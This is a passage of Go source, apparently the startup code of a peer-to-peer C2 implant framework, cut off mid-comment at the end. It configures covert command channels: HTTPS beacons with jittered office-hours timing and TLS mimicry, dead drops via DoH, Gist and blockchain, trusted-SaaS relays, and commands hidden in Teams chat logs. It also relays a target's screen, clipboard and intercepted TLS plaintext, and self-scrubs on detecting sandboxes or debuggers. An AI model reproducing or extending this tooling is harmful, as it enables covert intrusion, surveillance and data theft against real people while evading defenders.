		if !set["jitter-burst"] && profileNet.JitterBurst {
			*jitterBurst = true
		}
		if !set["work-hours"] && profileNet.WorkHoursStart != profileNet.WorkHoursEnd {
			*workHours = fmt.Sprintf("%d-%d", profileNet.WorkHoursStart, profileNet.WorkHoursEnd)
		}
		if !set["sleep-hours"] && profileNet.SleepStart != profileNet.SleepEnd {
			*sleepHours = fmt.Sprintf("%d-%d", profileNet.SleepStart, profileNet.SleepEnd)
		}
		if !set["poll-endpoints"] && len(profileNet.Endpoints) > 0 {
			*pollEndpoints = strings.Join(profileNet.Endpoints, ",")
		}
		// The profile carries long_poll as a bool; the flag is the concrete wait.
		// When requested and no explicit -poll-long, hold up to the max interval.
		if !set["poll-long"] && profileNet.LongPoll {
			*pollLong = *pollMax
		}
		if !set["tls-mimic"] && profileNet.TLSMimicSNI != "" {
			*tlsMimic = profileNet.TLSMimicSNI
		}
		if !set["gatekeeper"] && profileNet.Gatekeeper {
			*gatekeeper = true
		}
		if !set["cover-site"] && profileNet.CoverSite != "" {
			*coverSite = profileNet.CoverSite
		}
		if !set["obfs"] && profileNet.Obfs {
			*obfs = true
		}
		if !set["teams-poll"] && profileNet.TeamsPollMs > 0 {
			*teamsPoll = time.Duration(profileNet.TeamsPollMs) * time.Millisecond
		}
	}

	// Second phase: the profile fills the transport flags the command line left
	// unset, with the same parser, and a bad value there is just as fatal. Still
	// before DoH and any listener.
	var transportProf *evasion.NetworkConfig
	if profileRaw != nil {
		transportProf = &profileNet
	}
	transportCfg, err := tf.resolve(set, transportProf)
	if err != nil {
		logger.Fatal("%v", err)
	}
	transportMode := transportCfg.Transport

	var dohRes *resolver.DoHResolver
	if *dohEndpoint != "" {
		dohRes = resolver.NewDoHResolver(*dohEndpoint)
		dohRes.InstallGlobal()
	}

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	// Cover-DNS (blueprint 3.3): interleave decoy lookups with the real DoH-TXT
	// dead-drop queries. Tied to ctx so it stops on shutdown; a no-op without DoH.
	if *coverDNS && dohRes != nil {
		resolver.NewCoverDNS(dohRes, resolver.CoverDNSConfig{}).Start(ctx)
	}

	// Parse discovery mode
	var discoveryMode node.DiscoveryMode
	switch strings.ToLower(*disc) {
	case "dht":
		discoveryMode = node.DiscoveryDHT
	case "both":
		discoveryMode = node.DiscoveryBoth
	default:
		discoveryMode = node.DiscoveryMDNS
	}

	// The relay transport (-transport rly / rly+tcp), which has to be prepared
	// BEFORE the node and finished AFTER it.
	//
	// Before, because a relay node's only listen address is the relayed
	// address of its allocation, so the mesh has to exist by the time
	// node.NewNode builds the host. After, because three of the four
	// signaling channels ride objects that do not exist yet — the polling
	// client below needs the node's peer id, the trusted-site beacon and the
	// log reader are started further down — and the fourth needs the host.
	// rlyWiring holds the gap: it hands node.NewNode a mesh BUILDER (so the
	// node can supply the identity key the session certificate must carry)
	// and a signaler that loudly refuses until install gives it the real one.
	var rlyWire *rlyWiring
	if isRelayTransport(transportMode) {
		rlyOpts, err := tf.rly(set, transportMode)
		if err != nil {
			logger.Fatal("%v", err)
		}
		// NIL UNLESS -work-hours WAS ACTUALLY PASSED. The flag defaults to
		// 8-20, so handing the value over unconditionally would gate every
		// relay kit and leave one deployed at 03:00 with no transport and no
		// reason given. rlymesh.Config.WorkWindow is a pointer for exactly
		// this; `set` is the only thing here that knows the difference.
		//
		// A window that does not parse is fatal for the exclusive mode and a
		// warning for the bridge, which is the split install applies to a
		// signaling channel it cannot build: see rlyWorkWindowFor.
		window, err := rlyWorkWindowFor(transportMode, set["work-hours"], *workHours)
		if err != nil {
			logger.Fatal("%v", err)
		}
		rlyWire = newRlyWiring(*psk, transportMode, rlyOpts, window)
		// The allocation is ours to release: pkg/node borrows the mesh and
		// deliberately does not close it on a host teardown.
		//
		// A DEFER IS NOT ENOUGH ON ITS OWN. logger.Fatal is os.Exit, which
		// runs no deferred function, so from here to the end of main every
		// fatal path goes through rlyWire.fatal instead — which releases
		// first and is nil-safe for a kit with no wiring.
		// TestNoFatalInMainAbandonsTheAllocation is the guard on that.
		defer rlyWire.close()
	}

	// Initialize node
	n, err := node.NewNode(ctx, node.NodeConfig{
		ListenPort:       *listenPort,
		EnableRelay:      *enableRelay,
		AutoRelay:        *autoRelay,
		ForceRelay:       *forceRelay,
		StaticRelays:     forceRelayStatics(*forceRelay, *bootstrap),
		Transport:        transportMode,
		YggPeers:         transportCfg.YggPeers,
		YggListen:        transportCfg.YggListen,
		YggAllow:         transportCfg.YggAllow,
		YggSessionIdle:   transportCfg.YggSessionIdle,
		Discovery:        discoveryMode,
		WSPort:           *wsPort,
		PSK:              *psk,
		TLSSni:           *tlsMimic,
		IdentityPath:     *identityPath,
		EnableGatekeeper: *gatekeeper,
		CoverSite:        *coverSite,
		EnableObfs:       *obfs,
		ForwardSecrecy:   *forwardSecrecy,
		RlyMeshFunc:      rlyWire.meshFuncOrNil(),
	})
	if err != nil {
		// The builder may already have taken an allocation before whatever
		// failed below it, so this releases before it exits.
		rlyWire.fatal("Failed to create node: %v", err)
	}

	// Module S.6: enforce operator-signed BOFs before execution if requested.
	command.SetRequireSignedBOFs(*requireSigned)

	// Trust-anchor posture: without a baked operator key every signature check
	// fails closed. Refuse to start under strict enforcement (it could never
	// verify anything); otherwise warn loudly so the operator notices.
	if !signing.Configured() {
		if *requireSigned {
			// Deliberately opaque: no env-var name, module path, or build recipe
			// in the shipped binary's string table (OpSec — attribution/IOC
			// residual). Build guidance lives in build.sh/docs, not the implant.
			rlyWire.fatal("signed-BOF enforcement is enabled but no operator key is present; refusing to start")
		}
		logger.Warn("no operator signing key present — command/BOF signature verification is FAIL-CLOSED (nothing will be trusted)")
	}

	// Setup protocol
	cmdHandler := newCommandHandler(ctx, n, *psk, bakedModules(), signing.Configured())
	proto := protocol.NewProtocol(n, cmdHandler)
	cmdHandler.SetProtocol(proto)
	n.SetProtocol(proto)

	// Register SOCKS5 exit handler so this node can serve as a proxy exit
	socks.RegisterExitHandler(n)

	// Register the generic TCP-forward handler so this node can serve as a
	// `--via` mesh proxy hop (ldap/winrm/… tunnelled through the mesh).
	via.RegisterForwardHandler(n)

	// Handle radar pong responses
	proto.SetPongCallback(func(peerID, payload string) {
		radarMu.Lock()
		defer radarMu.Unlock()
		if radarActive {
			latency := time.Since(radarStart).Milliseconds()
			radarResults[peerID] = RadarResult{
				PeerID:    peerID,
				Latency:   latency,
				Timestamp: time.Now().Unix(),
			}
		}
	})

	// Handle topology responses
	proto.SetTopoCallback(func(peerID string, peers []string) {
		topoMu.Lock()
		defer topoMu.Unlock()
		if topoActive {
			topoGraph[peerID] = peers
		}
	})

	// Tell `info` how this implant is talking. pkg/command is the leaf and
	// cannot import pkg/node, so the node side fills the hook; see
	// pkg/command/linkfacts.go for why it is a hook and not an import.
	//
	// Counted live on every call rather than cached: "how the connection
	// currently runs" is a question about now, and a cached answer would be
	// confidently wrong the moment a session drops.
	command.LinkFacts = func() command.LinkInfo {
		li := command.LinkInfo{Transport: transportNameOf(transportMode)}
		for _, c := range n.Host().Network().Conns() {
			if node.IsOverlayAddr(c.RemoteMultiaddr().String()) {
				li.Overlay++
			} else {
				li.IP++
			}
		}
		return li
	}

	// Start discovery based on configured mode
	var mdnsDisc *discovery.MDNSDiscovery
	var dhtDisc *discovery.DHTDiscovery

	if startsMDNS(transportMode, discoveryMode) {
		discovery.SuppressMDNSWarnings()
		mdnsDisc = discovery.NewMDNSDiscovery(n, *mdnsTag)
		if err := mdnsDisc.Start(); err != nil {
			rlyWire.fatal("Failed to start mDNS discovery: %v", err)
		}
	}

	if discoveryMode == node.DiscoveryDHT || discoveryMode == node.DiscoveryBoth {
		var dhtPeers []string
		if *dhtBootstrap != "" {
			dhtPeers = strings.Split(*dhtBootstrap, ",")
		}
		dhtDisc = discovery.NewDHTDiscovery(n, dhtPeers...)
		if *rendezvous != "" {
			dhtDisc.SetRendezvous(*rendezvous)
		}
		// Derive rendezvous + DHT protocol extension from the PSK so discovery
		// carries no framework-identifying strings (blueprint IOC-R1/R2).
		dhtDisc.SetPSK(*psk)
		if err := dhtDisc.Start(); err != nil {
			rlyWire.fatal("Failed to start DHT discovery: %v", err)
		}
	}

	// Build the dead-drop cascade (resilient bootstrap, blueprint Module B).
	// Order: DoH-TXT (covert) -> Gist -> trusted-site -> chain OP_RETURN ->
	// HTTPS drops -> static offline fallback. Cheaper/quieter channels first;
	// the always-available static blob is the last resort.
	var cascade *discovery.Cascade
	if *psk != "" {
		var drops []discovery.DeadDrop
		for _, dom := range splitCSV(*deadDropDoHTXT) {
			drops = append(drops, discovery.NewDoHTXTDrop(dom, *dohEndpoint))
		}
		for _, u := range splitCSV(*deadDropGist) {
			drops = append(drops, discovery.NewGistDrop(u))
		}
		for _, u := range splitCSV(*deadDropLoTS) {
			drops = append(drops, discovery.NewLoTSDrop("", u, *psk))
		}
		for _, u := range splitCSV(*deadDropChain) {
			drops = append(drops, discovery.NewBlockchainDrop("", "", u))
		}
		for _, u := range splitCSV(*deadDropHTTP) {
			drops = append(drops, discovery.NewHTTPDrop(u))
		}
		// Image drops come after the text-based ones: decoding a carrier is a little
		// more work than reading a body, and the cascade stops at the first hit.
		for _, u := range splitCSV(*deadDropImage) {
			drops = append(drops, discovery.NewImageDrop(u))
		}
		if static := splitCSV(*deadDropStatic); len(static) > 0 {
			drops = append(drops, discovery.NewStaticDrop(static))
		}
		if len(drops) > 0 {
			cascade = discovery.NewCascade(*psk, drops...)
		}
	}

	// Assemble the initial bootstrap address set: explicit --bootstrap peers
	// plus any peers resolved from the dead-drop cascade at startup.
	var bootAddrs []string
	bootAddrs = append(bootAddrs, splitCSV(*bootstrap)...)
	if cascade != nil {
		rctx, rcancel := context.WithTimeout(ctx, 20*time.Second)
		if peers, err := cascade.Resolve(rctx); err != nil {
			logger.Debug("Dead-drop cascade: no peers at startup: %v", err)
		} else {
			logger.Info("Dead-drop cascade: resolved %d bootstrap peer(s)", len(peers))
			bootAddrs = append(bootAddrs, peers...)
		}
		rcancel()
	}

	// Start bootstrap discovery if we have any peers (explicit or drop-resolved).
	var bootDisc *discovery.BootstrapDiscovery
	if len(bootAddrs) > 0 || cascade != nil {
		bootDisc = discovery.NewBootstrapDiscovery(n, bootAddrs)
		if err := bootDisc.Start(); err != nil {
			rlyWire.fatal("Failed to start bootstrap discovery: %v", err)
		}
	}

	// Keep the mesh reachable: periodically re-resolve the cascade when peer
	// count is low and feed fresh peers into bootstrap discovery.
	if cascade != nil && bootDisc != nil {
		cascade.StartResilient(ctx, 1, 2*time.Minute, 5*time.Minute,
			func() int { return len(n.Host().Network().Peers()) },
			func(peers []string) { bootDisc.AddAddrs(peers) })
	}

	// ── Mesh resilience (blueprint Sprint 1) ──────────────────────────────────
	// Pin the peers that connect us to the wider mesh as bridges (Sprint 1.2):
	// bootstrap and DHT-bootstrap peers are articulation points, so the
	// ConnManager must never trim them under connection pressure.
	for _, addr := range bootAddrs {
		if _, err := n.MarkBridgeAddr(addr); err != nil {
			logger.Debug("bridge: skip %s: %v", addr, err)
		}
	}
	if *dhtBootstrap != "" {
		for _, addr := range strings.Split(*dhtBootstrap, ",") {
			if addr = strings.TrimSpace(addr); addr != "" {
				if _, err := n.MarkBridgeAddr(addr); err != nil {
					logger.Debug("bridge: skip dht %s: %v", addr, err)
				}
			}
		}
	}

	// Partition healing (Sprint 1.3): when we detect we've been cut off (no
	// peers, thin mesh, or all bridges unreachable), fire the recovery channels
	// we actually have — re-resolve the dead-drop cascade, re-walk the DHT, and
	// re-attempt the bootstrap peers — immediately instead of waiting out the
	// periodic loops. Only started when at least one recovery channel exists.
	healer := node.NewPartitionHealer(n, 1)
	haveHealer := false
	if cascade != nil && bootDisc != nil {
		healer.AddHealer(func(hctx context.Context) {
			if peers, err := cascade.Resolve(hctx); err == nil && len(peers) > 0 {
				bootDisc.AddAddrs(peers)
			}
		})
		haveHealer = true
	}
	if dhtDisc != nil {
		healer.AddHealer(func(hctx context.Context) { dhtDisc.Rewalk(hctx) })
		haveHealer = true
	}
	if bootDisc != nil {
		healer.AddHealer(func(hctx context.Context) { bootDisc.AddAddrs(bootAddrs) })
		haveHealer = true
	}
	if haveHealer {
		healer.Start(ctx)
	}

	// Graceful bridge handoff (Sprint 1.4): consume departure broadcasts so a
	// survivor learns about a departing neighbour's other neighbours, and (on our
	// own shutdown) announce ours so the mesh heals the hole we leave. Confined
	// to the PSK-private control topic. Only meaningful with a PSK.
	var resGossip *node.ResilienceGossip
	if *psk != "" {
		controlTopic := node.DeriveTopic(*psk, "mesh-control")
		resGossip = node.NewResilienceGossip(n, controlTopic, func(peers []string) {
			if bootDisc != nil {
				bootDisc.AddAddrs(peers)
			}
		})
		if err := resGossip.Start(ctx); err != nil {
			logger.Debug("resilience gossip: %v", err)
			resGossip = nil
		}
	}

	// Multi-operator collaboration plane (pkg/opchat): operator-to-operator chat +
	// presence roster on its own PSK-derived GossipSub topic. Every node runs it so
	// rascals relay the topic and transitively-connected operators reach each other;
	// only a signed-in operator (proto.PrivateKeyB64() != "") actually publishes.
	// The private key is read live via the closure so sign-in/sign-out is reflected
	// without re-wiring.
	opChat = opchat.New(n, *psk, *opName, func() string { return proto.PrivateKeyB64() })
	if err := opChat.Start(ctx); err != nil {
		logger.Debug("opchat: %v", err)
		opChat = nil
	} else {
		// M2: keep opchat's outer seal key in step with live mesh PSK rotation. On
		// every applied rotation the protocol invokes this with the new PSK + grace,
		// so operator chat follows the same rotation window as the wire envelope
		// (the topic re-Join stays the shared documented rest-gap).
		proto.SetRotationCallback(opChat.RotateSeal)
	}

	// Engagement-head sync (pkg/engsync): keeps the active engagement identity in
	// step between operators over a direct PSK-derived stream (no GossipSub fan-out
	// across non-owned rascals — OpSec footprint). Peers are discovered from the
	// opchat roster (no new beacon); only signed-in operators exchange heads.
	engSync = engsync.New(n, func() string { return proto.PrivateKeyB64() }, func() []peer.ID {
		if opChat == nil {
			return nil
		}
		var peers []peer.ID
		for _, r := range opChat.Snapshot().Roster {
			if r.Self || r.Op == "" {
				continue
			}
			if pid, err := peer.Decode(r.Op); err == nil {
				peers = append(peers, pid)
			}
		}
		return peers
	})
	if err := engSync.Start(ctx); err != nil {
		logger.Debug("engsync: %v", err)
		engSync = nil
	}

	// Declare TTL watcher early so closures below can reference it
	var ttlWatcher *stealth.TTLWatcher

	// Start IPC server (non-fatal: node still works as mesh peer without local controller)
	var server *ipc.RascalServer
	server, err = ipc.NewRascalServer(func(cmd string, args []string) string {
		return handleCommand(cmd, args, n, proto, server)
	})
	if err != nil {
		logger.Warn("IPC unavailable: %v (node runs without local controller)", err)
		server = nil
	}

	if server != nil {
		// Forward P2P responses to controller with command ID for correlation
		cmdHandler.SetResponseCallback(func(source, payload, cmdID string) {
			server.PushWithCmdID(payload, cmdID)
		})

		// Screen stream handler: relay incoming frames to controllers via IPC
		screenHandler := screen.NewStreamHandler(n)
		screenHandler.SetFrameCallback(func(peerID string, jpeg []byte) {
			b64 := base64.StdEncoding.EncodeToString(jpeg)
			server.PushWithCmdID(b64, "screen-"+peerID)
		})

		// Clipboard monitor relay: accept a target's clipboard-change stream and push
		// each entry (opaque JSON, base64'd like screen frames) up to the controller
		// over IPC, keyed by the target peer id. Nothing is parsed here.
		clipboardHandler := clipboard.NewStreamHandler(n)
		clipboardHandler.SetEntryCallback(func(peerID string, entryJSON []byte) {
			b64 := base64.StdEncoding.EncodeToString(entryJSON)
			server.PushWithCmdID(b64, "clip-"+peerID)
		})

		// Intercept relay: accept a target's TLS-capture stream, relay the opaque
		// framed plaintext up to the local controller over IPC (keyed by the target
		// peer id), and write RULES frames back down onto the same stream. No frame
		// is parsed here — the decoder/UI lives controller-side (pkg/tlsview).
		interceptRelay = command.NewInterceptRelay(n, server.PushWithCmdID)

		// Logtap relay: accept a target's host-telemetry stream and push the opaque
		// NDJSON envelopes up to the controller's Log Explorer over IPC (keyed by the
		// target peer id). One-way; nothing is parsed here (pkg/logmark, controller).
		logtapRelay = command.NewLogtapRelay(n, server.PushWithCmdID)

		// Notify controller on peer changes and touch TTL on activity
		n.PeerManager().SetCallback(func(peerID string, connected bool) {
			if ttlWatcher != nil {
				ttlWatcher.Touch()
			}
			if connected {
				server.PushEvent("peer_connected", peerID)
			} else {
				server.PushEvent("peer_disconnected", peerID)
			}
		})
	}

	// Burn tripwires (canaries). The alarm plane is a keyless, PSK-derived GossipSub
	// topic: any agent can raise a burn alarm with NO operator key/peer-id, and every
	// node relays it so a transitively-connected operator receives it. Every node
	// joins it (relay duty) even when this build carries no self-check — a nearby
	// burned agent still needs us to forward. onAlarm fires only for OTHER agents'
	// alarms (consume() skips our own): the operator's local rascal forwards the trip
	// up to its attached controller over IPC (harmless no-op on a target with no
	// controller). A rascal never rebuilds/morphs itself — that is operator-driven.
	var alarmGossip *node.AlarmGossip
	if *psk != "" {
		alarmGossip = node.NewAlarmGossip(n, *psk, func(payload []byte, from string) {
			if server != nil {
				server.PushEvent("canary_trip", string(payload))
			}
		})
		if err := alarmGossip.Start(ctx); err != nil {
			logger.Debug("alarm gossip: %v", err)
			alarmGossip = nil
		}
	}

	// Decode the baked canary config and, if this build is armed with a self-check,
	// run the mesh-native self-defense loop (V3 sandbox/debugger/out-of-scope/DoH +
	// V4 honeyfiles). A disabled/absent config is the fail-quiet common case.
	canCfg, canErr := canary.DecodeB64(buildtag.CanaryTokensB64)
	if canErr != nil {
		logger.Debug("canary: %v", canErr) // malformed bake → quietly no tripwires
	}
	if canCfg.BuildID == "" {
		canCfg.BuildID = buildtag.BuildID // fall back to the per-build id
	}
	if canCfg.SelfCheck.Enabled && canCfg.Enabled() {
		// notify: the alarm raise IS the notify (best-effort, link-down tolerated).
		alarmFn := func(t canary.TripEvent) error {
			if alarmGossip == nil {
				return nil // no PSK / plane down: local reaction still applies
			}
			payload, err := t.Marshal()
			if err != nil {
				return err
			}
			return alarmGossip.Raise(payload, 750*time.Millisecond)
		}
		// scrub: remove any planted honeyfiles and exit promptly and quietly. In-
		// memory keys/state are released on exit (not zeroed mid-flight) — the same
		// ephemeral model the rest of the agent uses.
		var canEngine *canary.Engine
		reactFn := func(t canary.TripEvent) {
			logger.Warn("burn tripwire: %s — self-scrubbing", t.Summary())
			if canEngine != nil {
				canEngine.Cleanup()
			}
			cancel()
			time.Sleep(300 * time.Millisecond)
			os.Exit(0)
		}
		canEngine = canary.NewEngine(canCfg, alarmFn, reactFn, resolver.NewDoHResolver(""))
		safego.Go("canary-selfcheck", func() {
			defer canEngine.Cleanup() // clean shutdown leaves no decoy behind
			canEngine.Run(ctx)
		})
	}

	// The relay transport's signaling channel, second half. rlyDeps carries the
	// channels and clients the chosen backend rides; each is filled in by the
	// block that starts the thing it names, and rlyWire.install below either
	// finds what -rly-signal asked for or says which channel is missing.
	//
	// The two feeds are buffered channels rather than direct calls because the
	// loops that fill them are the command path: a signaling record arrives on
	// the same read as an operator command, and the read must not block on a
	// signaling backend nobody is awaiting through.
	var rlyDepsHave rlyDeps
	var rlyPollFeed chan string
	var rlyLogFeed chan teamsc2.Command
	if rlyWire != nil {
		switch rlyWire.token() {
		case rlySignalPoll:
			rlyPollFeed = make(chan string, rlyRecordBuffer)
		case rlySignalLog:
			rlyLogFeed = make(chan teamsc2.Command, rlyRecordBuffer)
		}
	}

	// Start HTTPS polling fallback if configured
	var pollClient *polling.Client
	if *pollURL != "" {
		// Human-jitter activity schedule (blueprint Sprint 2.x). A zero-value
		// HumanSchedule left in the config makes NewClient apply its default
		// overnight slowdown; a parsed window overrides that edge. (Disabling BOTH
		// windows yields the zero value, so NewClient falls back to the default
		// schedule — to run fully flat, widen poll-min/poll-max instead.)
		sched, schedWarns := applyHourWindows(*workHours, *sleepHours)
		for _, w := range schedWarns {
			// Loud on purpose: a silently disabled window is the difference
			// between "quiet outside office hours" and "beaconing all night".
			logger.Warn("%s", w)
		}
		pollClient = polling.NewClient(polling.ClientConfig{
			URL:          *pollURL,
			PSK:          *psk,
			AgentID:      n.ID().String(),
			MinInterval:  *pollMin,
			MaxInterval:  *pollMax,
			JitterPct:    *pollJitter,
			JitterSigma:  *jitterSigma,
			JitterMaxMul: *jitterMax,
			Burst:        *jitterBurst,
			Schedule:     sched,
			Endpoints:    splitCSV(*pollEndpoints),
			LongPollWait: *pollLong,
			// Malleable-C2 HTTP identity from the -profile YAML (ADV-6). Empty
			// values keep the built-in Chrome fingerprint.
			UserAgent: profileNet.UserAgent,
			TLSHello:  profileNet.TLSHello,
			Headers:   profileNet.Headers,
			// Runtime posture (ADV-1 honesty fix): zero decrypted task/result
			// plaintext buffers once consumed when the profile asks for it.
			ScrubBuffers: profileScrubBuffers,
		})
		pollClient.Start()

		// Runtime beacon re-timing bridge: let a signed `retime` peer command
		// reconfigure this live polling client's cadence (fence/jitter/schedule)
		// without a restart. The update is partial — a nil field leaves that knob
		// alone — so it is merged onto the current timing before UpdateTiming
		// re-applies it (and re-normalizes any zeroed field to the framework
		// default, same as launch). Registered only when a beacon exists; with no
		// -poll-url the hook stays nil and `retime` reports itself unavailable.
		command.SetRetimeHook(func(up command.TimingUpdate) (string, error) {
			t := pollClient.CurrentTiming()
			if up.MinInterval != nil {
				t.MinInterval = *up.MinInterval
			}
			if up.MaxInterval != nil {
				t.MaxInterval = *up.MaxInterval
			}
			if up.JitterPct != nil {
				t.JitterPct = *up.JitterPct
			}
			if up.JitterSigma != nil {
				t.JitterSigma = *up.JitterSigma
			}
			if up.JitterMaxMul != nil {
				t.JitterMaxMul = *up.JitterMaxMul
			}
			if up.Burst != nil {
				t.Burst = *up.Burst
			}
			if up.WorkStart != nil {
				t.Schedule.WorkStart = *up.WorkStart
			}
			if up.WorkEnd != nil {
				t.Schedule.WorkEnd = *up.WorkEnd
			}
			if up.SleepStart != nil {
				t.Schedule.SleepStart = *up.SleepStart
			}
			if up.SleepEnd != nil {
				t.Schedule.SleepEnd = *up.SleepEnd
			}
			if !up.Empty() {
				pollClient.UpdateTiming(t)
			}
			return formatBeaconTiming(pollClient.CurrentTiming(), up.Empty()), nil
		})

		// Runtime HTTP-identity hot-swap bridge: let a signed `reident` peer
		// command re-skin this live polling client's malleable-C2 identity
		// (User-Agent, uTLS ClientHello family, extra headers) without a restart.
		// Like retime the update is partial — a nil scalar leaves that knob alone —
		// so it is merged onto the current identity before UpdateIdentity re-applies
		// it (the uTLS transport is rebuilt only on a tls_hello change). Headers
		// carry per-key edits: ClearHeaders replaces the whole set, otherwise the
		// keys are merged onto the live set and an empty value deletes that header.
		command.SetReidentHook(func(up command.IdentityUpdate) (string, error) {
			ua, hello, hdr := pollClient.CurrentIdentity()
			if up.UserAgent != nil {
				ua = *up.UserAgent
			}
			if up.TLSHello != nil {
				hello = *up.TLSHello
			}
			if up.ClearHeaders {
				hdr = nil
			}
			if len(up.Headers) > 0 {
				if hdr == nil {
					hdr = make(map[string]string, len(up.Headers))
				}
				for k, v := range up.Headers {
					if v == "" {
						delete(hdr, k) // empty value = delete the header
					} else {
						hdr[k] = v
					}
				}
			}
			if !up.Empty() {
				pollClient.UpdateIdentity(ua, hello, hdr)
			}
			ua2, hello2, hdr2 := pollClient.CurrentIdentity()
			return formatBeaconIdentity(ua2, hello2, hdr2, up.Empty()), nil
		})

		go func() {
			for cmd := range pollClient.Commands() {
				// A signaling record is not a command. It arrives on this
				// same read, so this loop is the only place the two can be
				// told apart — see rlyOfferPayload. Untagged, IsRecord is
				// false for everything and the executor gets every payload.
				if rlyPollFeed != nil && rlysig.IsRecord(cmd.Payload) {
					rlyOfferPayload(rlyPollFeed, cmd.Payload)
					continue
				}
				output, err := cmdHandler.Executor().Execute(
					context.Background(), cmd.Payload,
				)
				if err != nil {
					output = redactErr(err)
				}
				pollClient.SendResult(cmd.CmdID, output)
			}
		}()
		if rlyPollFeed != nil {
			rlyDepsHave.pollFeed = rlyPollFeed
			rlyDepsHave.pollSubmit = rlyPollSubmit(pollClient, rlyCorrelationID)
		}
		logger.Info("Polling fallback enabled: %s (interval %v-%v)", *pollURL, *pollMin, *pollMax)
	}

	// Start Living-off-Trusted-Sites C2 fallback if a backend is configured
	// (blueprint Module E). This is a low-and-slow last resort: it relays
	// commands/results through a trusted SaaS the target already uses when both
	// the mesh and the HTTPS polling fallback are unreachable.
	var lotsBeacon *lots.Beacon
	if backend := buildLoTSBackend(); backend != nil && *psk == "" {
		// LoTS carries no static-marker fallback (blueprint Sprint 0.4): without a
		// PSK there is no per-deployment marker to derive, so the channel would be
		// disabled. Refuse loudly instead of silently beaconing to a dead channel.
		logger.Warn("LoTS backend configured but no --psk/$MESH_PSK set — LoTS requires a PSK (no static-marker fallback); LoTS disabled")
	} else if backend != nil {
		lotsBeacon = lots.NewBeacon(lots.BeaconConfig{
			Channel:     lots.NewChannel(backend, *psk),
			AgentID:     n.ID().String(),
			MinInterval: *lotsMin,
			MaxInterval: *lotsMax,
		})
		lotsBeacon.Start()

		go func() {
			for cmd := range lotsBeacon.Commands() {
				output, err := cmdHandler.Executor().Execute(context.Background(), cmd.Payload)
				if err != nil {
					output = redactErr(err)
				}
				lotsBeacon.SendResult(cmd.CmdID, output)
			}
		}()
		if rlyWire != nil && rlyWire.token() == rlySignalSite {
			// The BACKEND is shared with the beacon and the lots.Channel is
			// not: pkg/rlyback builds its own Channel on a separately derived
			// PSK, so a signaling record and a beacon payload carry different
			// markers on the same site. The cadence is this wiring's, because
			// the backend may not start a timer of its own — it would be a
			// beacon the deployment did not ask for — and the beacon's own
			// tick is not exposed. The honest cost is one extra read of the
			// site per -lots-min, on a channel the kit already reads.
			tk := time.NewTicker(*lotsMin)
			defer tk.Stop()
			rlyDepsHave.lotsBackend = backend
			rlyDepsHave.lotsCadence = tk.C
		}
		logger.Info("LoTS fallback enabled: %s (interval %v-%v)", backend.Name(), *lotsMin, *lotsMax)
	}

	// Teams-log covert command channel (pkg/teamsc2). The operator injects an
	// AES-256-GCM-sealed command into a Teams chat message; Teams caches the full
	// HTML (invisible span included) in a LOCAL log file, which we tail-follow.
	// There is no inbound network traffic on receive — only a local file read.
	// Results return over the MESH via SendResponseWithCmdID(OpID, output, CmdID)
	// (the operator embedded its peer id + correlation id in the sealed payload),
	// so Teams is never used as a response channel and no central C2 is required.
	if *teamsPoll > 0 {
		if *psk == "" {
			logger.Warn("--teams-poll set but no --psk/$MESH_PSK — the Teams channel derives its key from the PSK; disabled")
		} else if reader, err := teamsc2.NewReader(*psk, *teamsPoll); err != nil {
			// ErrTeamsNotFound (Teams absent / no cached messages) is expected on
			// hosts without Teams — disable quietly rather than failing to start.
			logger.Debug("Teams-log channel unavailable, disabled: %v", err)
		} else {
			logger.Info("Teams-log channel enabled: %d log file(s), poll %v", len(reader.Paths()), reader.Interval())
			if rlyLogFeed != nil {
				// The shim rlyback.CommandPoll's doc calls the REQUIRED
				// wiring: this backend is fed from the loop that reads the
				// log rather than polling the log itself. Passing
				// reader.Poll straight in is safe only where this backend is
				// the log's sole consumer, and here it is not — the executor
				// is the other one — so the direct wiring would eat one real
				// operator command per Await window.
				tk := time.NewTicker(reader.Interval())
				defer tk.Stop()
				rlyDepsHave.logPoll = rlyDrainCommands(rlyLogFeed)
				rlyDepsHave.logCadence = tk.C
			}
			safego.GoOnce("teams-reader", func() {
				reader.Run(ctx, func(c teamsc2.Command) {
					if rlyLogFeed != nil && rlysig.IsRecord(c.Cmd) {
						rlyOfferCommand(rlyLogFeed, c)
						return
					}
					output, err := cmdHandler.Executor().Execute(context.Background(), c.Cmd)
					if err != nil {
						output = redactErr(err)
					}
					if c.OpID == "" {
						logger.Debug("Teams command %s has no operator id; result dropped", c.CmdID)
						return
					}
					// Response returns over the mesh (never Teams), correlated by CmdID.
					proto.SendResponseWithCmdID(c.OpID, output, c.CmdID)
				})
			})
		}
	}

	// The relay transport's signaling backend goes in here, which is the
	// latest of the three channel blocks above and so the first point at
	// which all four candidates exist. Until this runs, every rendezvous the
	// mesh attempts fails with an error naming the channel that is not up —
	// which is what that window is for, and why it is not a queue.
	//
	// It also starts the peerstore feeder, which is what rlymesh.Learned
	// exists for: a re-signalled relayed address reaches the swarm by the
	// ordinary route instead of the transport substituting an address libp2p
	// never handed it.
	if rlyWire != nil {
		rlyWire.install(ctx, n, rlyDepsHave)
	}

	// Start TTL watcher if configured
	if *maxLifetime > 0 || *maxSilence > 0 {
		ttlWatcher = stealth.NewTTLWatcher(stealth.TTLConfig{
			MaxLifetime: *maxLifetime,
			MaxSilence:  *maxSilence,
		})
		ttlWatcher.Start()
		logger.Debug("TTL watcher: lifetime=%v silence=%v", *maxLifetime, *maxSilence)
	}

	// Malleable-C2 profile hot-reload (ADV-6): on a reload signal (SIGHUP on
	// Unix; no-op on Windows) re-read the profile file and live-swap the beacon's
	// HTTP identity (UA / uTLS hello / headers) + re-apply process disguise —
	// without restarting the implant, so an operator can rotate the on-wire
	// fingerprint mid-engagement. The environmental-keying gate is startup-only:
	// an already-keyed, running session is deliberately NOT torn down on reload
	// (we re-evaluate only to surface drift under -debug).
	if sigs := reloadSignals(); len(sigs) > 0 && *profilePath != "" {
		reloadCh := make(chan os.Signal, 1)
		signal.Notify(reloadCh, sigs...)
		safego.GoOnce("profile-reload", func() {
			for {
				select {
				case <-ctx.Done():
					return
				case <-reloadCh:
					raw, err := os.ReadFile(*profilePath)
					if err != nil {
						logger.Debug("profile hot-reload: read %s: %v", *profilePath, err)
						continue
					}
					prof, err := evasion.DecodeProfileYAML(raw)
					if err != nil {
						logger.Debug("profile hot-reload: %v", err)
						continue
					}
					if pollClient != nil {
						pollClient.UpdateIdentity(prof.Network.UserAgent, prof.Network.TLSHello, prof.Network.Headers)
						// Live-swap the beacon cadence too (fence, ±jitter, log-normal
						// σ/cap, burst, activity schedule). Unlike the launch path this
